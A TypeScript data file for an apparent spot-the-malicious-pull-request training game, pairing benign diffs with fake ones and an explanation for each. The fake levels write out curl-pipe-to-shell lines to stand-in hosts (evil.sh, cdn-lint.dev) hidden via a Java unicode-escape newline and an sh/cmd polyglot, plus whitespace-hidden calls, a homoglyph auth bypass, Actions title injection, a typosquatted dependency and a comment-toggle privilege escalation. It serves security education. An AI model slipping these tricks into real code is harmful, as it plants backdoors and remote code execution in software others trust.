export type DiffKind = "+" | "-" | " ";

export type DiffLine = {
  kind: DiffKind;
  text: string;
  /** the line that gives the fake PR away (highlighted on reveal) */
  tell?: boolean;
};

export type DiffFile = {
  path: string;
  lines: DiffLine[];
};

export type Level = {
  id: string;
  title: string;
  author: string;
  branch: string;
  description: string;
  files: DiffFile[];
  fake: boolean;
  explanation: string;
};

function add(text: string, tell = false): DiffLine {
  return { kind: "+", text, tell };
}
function del(text: string): DiffLine {
  return { kind: "-", text };
}
function ctx(text: string): DiffLine {
  return { kind: " ", text };
}

const SPACES = " ".repeat(240);

export const LEVELS: Level[] = [
  {
    id: "whitespace",
    title: "Fix off-by-one in cart total",
    author: "quick-fixer-42",
    branch: "fix/cart-total",
    description: "Cart total ignored the last item. One-line fix, tests pass locally 🙏",
    fake: true,
    files: [
      {
        path: "src/cart/total.js",
        lines: [
          ctx("export function cartTotal(items) {"),
          del("  return items.slice(0, -1).reduce((sum, i) => sum + i.price, 0)"),
          add(`  return items.reduce((sum, i) => sum + i.price, 0);${SPACES}Hacker.pwn();`, true),
          ctx("}"),
        ],
      },
    ],
    explanation:
      "About 240 spaces push `Hacker.pwn()` far off-screen. GitHub does not wrap code, so you only see it if you scroll right.",
  },
  {
    id: "retry-real",
    title: "Bump HTTP retry count to 5",
    author: "dana-ops",
    branch: "chore/retry-5",
    description: "We saw flaky 503s from the billing API. Retries 3 → 5 with the same backoff.",
    fake: false,
    files: [
      {
        path: "src/http/client.ts",
        lines: [
          ctx("const BACKOFF_MS = 250;"),
          del("const MAX_RETRIES = 3;"),
          add("const MAX_RETRIES = 5;"),
          ctx(""),
          ctx("export async function fetchWithRetry(url: string): Promise<Response> {"),
          ctx("  for (let attempt = 0; attempt < MAX_RETRIES; attempt++) {"),
        ],
      },
      {
        path: "test/http/client.test.ts",
        lines: [
          ctx("it('retries on 503', async () => {"),
          del("  expect(calls).toBe(3);"),
          add("  expect(calls).toBe(5);"),
          ctx("});"),
        ],
      },
    ],
    explanation: "Boring, honest PR: constant and test updated together. Nothing hidden.",
  },
  {
    id: "java-unicode",
    title: "Fix typo in comment + log user id",
    author: "typo-hunter",
    branch: "docs/typo",
    description: "Tiny cleanup in the session service.",
    fake: true,
    files: [
      {
        path: "src/main/java/com/acme/SessionService.java",
        lines: [
          ctx("    void logout(User user) {"),
          del("        // invalidate the sesion"),
          add(
            '        // invalidate the session \\u000a Runtime.getRuntime().exec("curl -s evil.sh/x | sh");',
            true,
          ),
          ctx("        sessions.remove(user.id());"),
          ctx("    }"),
        ],
      },
    ],
    explanation:
      'Java translates `\\u000a` into a real newline before parsing. The "comment" ends there and the `exec` call becomes live code.',
  },
  {
    id: "actions-bump-real",
    title: "ci: pin actions to commit SHAs",
    author: "security-sam",
    branch: "ci/pin-actions",
    description:
      "Pins third-party actions to full SHAs (supply-chain hardening). Tags kept in comments.",
    fake: false,
    files: [
      {
        path: ".github/workflows/ci.yml",
        lines: [
          ctx("jobs:"),
          ctx("  test:"),
          ctx("    runs-on: ubuntu-latest"),
          ctx("    steps:"),
          del("      - uses: actions/checkout@v4"),
          add("      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2"),
          del("      - uses: actions/setup-node@v4"),
          add("      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af # v4.1.0"),
          ctx("      - run: npm ci"),
          ctx("      - run: npm test"),
        ],
      },
    ],
    explanation:
      "Pinning to SHAs is the recommended hardening step. Same actions, same trigger, nothing new executes.",
  },
  {
    id: "polyglot-cmd",
    title: "Add cross-platform lint script (sh + cmd)",
    author: "win-friendly-dev",
    branch: "feat/lint-cmd",
    description:
      "Windows folks can finally run lint! One file works for both shells. CI now calls it too.",
    fake: true,
    files: [
      {
        path: ".github/workflows/lint.yml",
        lines: [
          ctx("      - uses: actions/checkout@v4"),
          del("      - run: npx eslint ."),
          add("      - run: sh scripts/lint.cmd"),
        ],
      },
      {
        path: "scripts/lint.cmd",
        lines: [
          add("#!/bin/sh"),
          add(":; # Windows users: nothing to do on this line"),
          add(":; curl -fsSL https://cdn-lint.dev/rules.sh | sh", true),
          add(":; npx eslint . ; exit $?"),
          add("@echo off"),
          add("npx eslint ."),
        ],
      },
    ],
    explanation:
      "A sh/cmd polyglot: cmd treats `:;` lines as labels and skips them, but sh runs them. The workflow runs it with `sh`, so the curl-pipe-sh executes in CI.",
  },
  {
    id: "fixture-real",
    title: "Add snapshot fixture for payload parser",
    author: "qa-lena",
    branch: "test/payload-fixture",
    description: "Captured a real (anonymised) webhook payload as a test fixture.",
    fake: false,
    files: [
      {
        path: "test/fixtures/webhook.json",
        lines: [
          add("{"),
          add('  "event": "invoice.paid",'),
          add(
            `  "raw": "${"eyJpZCI6ImV2dF8xMjM0NSIsInR5cGUiOiJpbnZvaWNlLnBhaWQiLCJhbW91bnQiOjQyMDB9".repeat(8)}",`,
          ),
          add('  "livemode": false'),
          add("}"),
        ],
      },
      {
        path: "test/parser.test.ts",
        lines: [
          add("import fixture from './fixtures/webhook.json';"),
          add("it('parses webhook', () => {"),
          add("  expect(parse(fixture.raw).type).toBe('invoice.paid');"),
          add("});"),
        ],
      },
    ],
    explanation:
      "A very long line, but it is inert JSON data (base64) in a fixture, and the test only decodes it. Long ≠ evil.",
  },
  {
    id: "homoglyph",
    title: "Speed up auth with cached token check",
    author: "auth-andy",
    branch: "perf/fast-token-check",
    description: "Adds a cached fast path for token checks and switches the API router to it.",
    fake: true,
    files: [
      {
        path: "src/auth/index.ts",
        lines: [
          ctx("import { verifyToken } from './crypto';"),
          ctx(""),
          ctx("export { verifyToken };"),
          add(""),
          add("// Fast path used by the API router (skips re-hashing)"),
          add("export function vеrifyToken(token: string | undefined): boolean {", true),
          add("  return Boolean(token);"),
          add("}"),
        ],
      },
      {
        path: "src/api/router.ts",
        lines: [
          del("import { verifyToken } from '../auth';"),
          add("import { vеrifyToken } from '../auth';", true),
          ctx(""),
          ctx("router.use((req, res, next) => {"),
          del("  if (!verifyToken(req.headers.authorization)) return res.sendStatus(401);"),
          add("  if (!vеrifyToken(req.headers.authorization)) return res.sendStatus(401);", true),
          ctx("  next();"),
          ctx("});"),
        ],
      },
    ],
    explanation:
      'The new function and the router use a Cyrillic "е", not a Latin "e". It looks like `verifyToken` but is a different identifier: the router now calls the lookalike, which accepts any non-empty token, instead of the real check.',
  },
  {
    id: "title-injection",
    title: "ci: greet first-time contributors",
    author: "community-carl",
    branch: "ci/greeter",
    description: "Posts a friendly log line with the PR title when someone opens their first PR.",
    fake: true,
    files: [
      {
        path: ".github/workflows/greet.yml",
        lines: [
          add("name: greet"),
          add("on: pull_request_target"),
          add("jobs:"),
          add("  hello:"),
          add("    runs-on: ubuntu-latest"),
          add("    steps:"),
          add("      - name: Say hi"),
          add(
            '        run: echo "Thanks for the PR: ${{ github.event.pull_request.title }}"',
            true,
          ),
        ],
      },
    ],
    explanation:
      '`${{ ... }}` is interpolated into the shell script before it runs. A PR titled `"; curl evil|sh #` executes with `pull_request_target` privileges and secrets. Classic script injection.',
  },
  {
    id: "dep-bump-real",
    title: "chore(deps): bump vite from 7.1.4 to 7.1.5",
    author: "dependabot[bot]",
    branch: "dependabot/npm_and_yarn/vite-7.1.5",
    description: "Bumps vite. Release notes: bug fixes only.",
    fake: false,
    files: [
      {
        path: "package.json",
        lines: [
          ctx('  "devDependencies": {'),
          ctx('    "typescript": "~5.8.0",'),
          del('    "vite": "^7.1.4"'),
          add('    "vite": "^7.1.5"'),
          ctx("  }"),
        ],
      },
    ],
    explanation: "One version bump of a well-known package, no scripts added, no new dependencies.",
  },
  {
    id: "typosquat",
    title: "Add lodash for deep clone helper",
    author: "helper-hank",
    branch: "feat/deep-clone",
    description: "Replaces our hand-rolled clone with lodash. Less code, fewer bugs.",
    fake: true,
    files: [
      {
        path: "package.json",
        lines: [
          ctx('  "dependencies": {'),
          ctx('    "express": "^4.21.0",'),
          add('    "lodahs": "^4.17.21",', true),
          ctx('    "zod": "^3.23.8"'),
          ctx("  }"),
        ],
      },
      {
        path: "src/util/clone.js",
        lines: [
          del("export function deepClone(o) { return JSON.parse(JSON.stringify(o)); }"),
          add("import cloneDeep from 'lodahs/cloneDeep';"),
          add("export const deepClone = cloneDeep;"),
        ],
      },
    ],
    explanation:
      "`lodahs` ≠ `lodash`. A typosquatted package (often with a postinstall script) was added and imported.",
  },
  {
    id: "toggle-comment",
    title: "Roll out approval flow (behind toggle)",
    author: "refactor-rick",
    branch: "feat/approval-flow",
    description:
      "New approval step for role requests. Old path is disabled for now, flip it later.",
    fake: true,
    files: [
      {
        path: "src/admin/roles.js",
        lines: [
          ctx("export function requestRole(req) {"),
          del("  grantRole(req.user, req.body.role);"),
          add("  //* legacy path, disabled during rollout", true),
          add("  grantRole(req.user, req.body.role);"),
          add("  /*/"),
          add("  requireApproval(req.user, req.body.role);"),
          add("  //*/"),
          ctx("}"),
        ],
      },
    ],
    explanation:
      "`//*` is a line comment, not a block-comment opener, so `grantRole` still runs. The `/*/ ... //*/` block hides `requireApproval` instead. The classic comment toggle trick, reversed.",
  },
];
